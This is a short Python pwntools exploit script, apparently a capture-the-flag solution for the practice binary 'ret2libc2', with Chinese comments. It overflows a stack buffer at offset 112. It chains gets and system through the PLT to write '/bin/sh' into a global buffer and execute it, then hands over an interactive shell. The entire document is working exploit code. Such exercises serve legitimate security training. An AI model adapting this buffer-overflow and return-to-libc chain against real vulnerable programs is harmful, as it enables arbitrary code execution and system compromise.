from pwn import *

context.binary = elf = ELF("./ret2libc2")
context.arch = "i386"
context.os = "linux"
context.log_level = "error"

offset = 112
pop_ebx_ret = 0x0804843d
buf2 = elf.symbols["buf2"]

payload = flat(
    b"A" * offset,
    elf.plt["gets"],       # gets(buf2)，读取第二阶段的字符串
    pop_ebx_ret,           # gets 返回后执行
    buf2,                  # gets 的参数；同时作为 pop ebx 的弹出值
    elf.plt["system"],     # system(buf2)
    0xdeadbeef,            # system 的占位返回地址
    buf2                   # system 的参数
)

io = process(elf.path)
io.sendlineafter(b"What do you think ?", payload)
io.sendline(b"/bin/sh")
io.interactive()